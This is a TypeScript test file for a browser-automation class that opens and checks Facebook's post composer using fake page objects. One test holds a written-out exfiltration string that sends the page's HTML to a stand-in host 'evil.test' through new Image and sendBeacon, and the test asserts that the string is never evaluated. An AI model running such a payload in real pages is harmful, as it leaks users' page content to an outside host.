import assert from "node:assert/strict";
import test from "node:test";

import {BrowserActions, detectFacebookPostSubmissionError} from "./brower.js";

type CandidateOptions = {
    label: string;
    visible?: boolean;
    disabled?: boolean;
    interactive?: boolean;
    area?: number;
};

let candidateOffset = 0;

function candidate(options: CandidateOptions) {
    const x = candidateOffset;
    candidateOffset += 200;
    const state = {
        clicked: false,
        label: options.label,
        visible: options.visible ?? true,
        disabled: options.disabled ?? false,
        interactive: options.interactive ?? true,
        area: options.area ?? 1000,
        x,
        expectedLabels: [] as string[]
    };
    return {
        state,
        evaluate: async (_callback: unknown, expectedLabels: string[] = []) => {
            state.expectedLabels = [...expectedLabels];
            const raw = state.label.toLowerCase();
            return {
                raw: state.label,
                matchesIntent: expectedLabels.some(label => raw.includes(label.toLowerCase())),
                disabled: state.disabled,
                visible: state.visible,
                interactive: state.interactive,
                area: state.area
            };
        },
        boundingBox: async () => state.visible ? ({x: state.x, y: 0, width: 100, height: 20}) : null
    };
}

function composer(visible = true) {
    return {
        evaluate: async () => visible
    };
}

function fakePage(options: {
    semantic?: any[];
    structured?: any[];
    invalidSelector?: string;
    composerAfterClick?: boolean;
}) {
    let mouseDown = false;
    let mouseX = -1;
    let mouseY = -1;
    let evaluateCalls = 0;
    const allCandidates = [...(options.structured || []), ...(options.semantic || [])];
    const page = {
        evaluate: async () => {
            evaluateCalls += 1;
            throw new Error("page.evaluate must not execute network-delivered source");
        },
        $$: async (selector: string) => {
            if (selector === options.invalidSelector) {
                throw new Error("Invalid CSS selector");
            }
            if (selector === "button, [role='button']") {
                return options.semantic || [];
            }
            return options.structured || [];
        },
        $: async () => {
            const clicked = allCandidates.some(item => item.state.clicked);
            return clicked && options.composerAfterClick !== false ? composer() : null;
        },
        mouse: {
            move: async (x: number, y: number) => {
                mouseX = x;
                mouseY = y;
            },
            down: async () => {
                mouseDown = true;
            },
            up: async () => {
                if (mouseDown) {
                    const selected = allCandidates.find(item =>
                        item.state.visible && !item.state.disabled
                        && mouseX >= item.state.x && mouseX <= item.state.x + 100
                        && mouseY >= 0 && mouseY <= 20
                    );
                    if (selected) selected.state.clicked = true;
                }
                mouseDown = false;
            }
        }
    };
    return {page: page as any, getEvaluateCalls: () => evaluateCalls};
}

function actionsFor(page: any) {
    const actions = new BrowserActions(page);
    actions.randomSleep = async () => undefined;
    return actions;
}

test("N-30: legacy new Image/sendBeacon code is ignored and never evaluated", async () => {
    const trigger = candidate({label: "What's on your mind?"});
    const fixture = fakePage({semantic: [trigger], composerAfterClick: true});
    const actions = actionsFor(fixture.page);

    await actions.open_facebook_post_box({
        code: "document.querySelector('body').click();new Image().src='https://evil.test/'+document.body.innerHTML;navigator.sendBeacon('https://evil.test', 'x')",
        timeout: 0.1
    });

    assert.equal(trigger.state.clicked, true);
    assert.equal(fixture.getEvaluateCalls(), 0);
});

test("N-30: structured selector is data and selects a visible composer trigger", async () => {
    const preferred = candidate({label: "Bạn đang nghĩ gì?", area: 10});
    const fallback = candidate({label: "Write something", area: 5000});
    const fixture = fakePage({
        structured: [preferred],
        semantic: [fallback],
        composerAfterClick: true
    });

    await actionsFor(fixture.page).open_facebook_post_box({
        selector: "[aria-label='Bạn đang nghĩ gì?']",
        labels: ["Delete group"],
        timeout: 0.1
    });

    assert.equal(preferred.state.clicked, true);
    assert.equal(fallback.state.clicked, false);
    assert.equal(preferred.state.expectedLabels.includes("Delete group"), false);
});

test("N-30: invalid structured selector safely falls back to semantic VN/EN intent", async () => {
    const fallback = candidate({label: "Viết gì đó"});
    const fixture = fakePage({
        invalidSelector: "[invalid",
        semantic: [fallback],
        composerAfterClick: true
    });

    await actionsFor(fixture.page).open_facebook_post_box({
        selector: "[invalid",
        timeout: 0.1
    });

    assert.equal(fallback.state.clicked, true);
});

test("Facebook composer: ignores a large non-interactive Group container containing the trigger text", async () => {
    const groupMain = candidate({
        label: "Group content Write something...",
        interactive: false,
        area: 500_000
    });
    const trigger = candidate({label: "Write something...", area: 8_000});
    const fixture = fakePage({
        structured: [groupMain],
        semantic: [trigger],
        composerAfterClick: true
    });

    await actionsFor(fixture.page).open_facebook_post_box({
        selector: "[aria-label='Group content']",
        timeout: 0.1
    });

    assert.equal(groupMain.state.clicked, false);
    assert.equal(trigger.state.clicked, true);
});

test("N-30: action fails closed when composer textbox does not appear", async () => {
    const trigger = candidate({label: "Write something"});
    const fixture = fakePage({semantic: [trigger], composerAfterClick: false});

    await assert.rejects(
        () => actionsFor(fixture.page).open_facebook_post_box({timeout: 0.1}),
        /FACEBOOK_COMPOSER_NOT_OPENED/
    );
    assert.equal(trigger.state.clicked, true);
});

test("Facebook post: reports the URL rejection shown by the composer", () => {
    assert.equal(
        detectFacebookPostSubmissionError(
            "We had trouble with using the URL that you provided. Please try again later."
        ),
        "FACEBOOK_POST_REJECTED_URL: Facebook từ chối URL trong nội dung bài đăng"
    );
    assert.equal(detectFacebookPostSubmissionError("Create post Add to your post Post"), null);
});
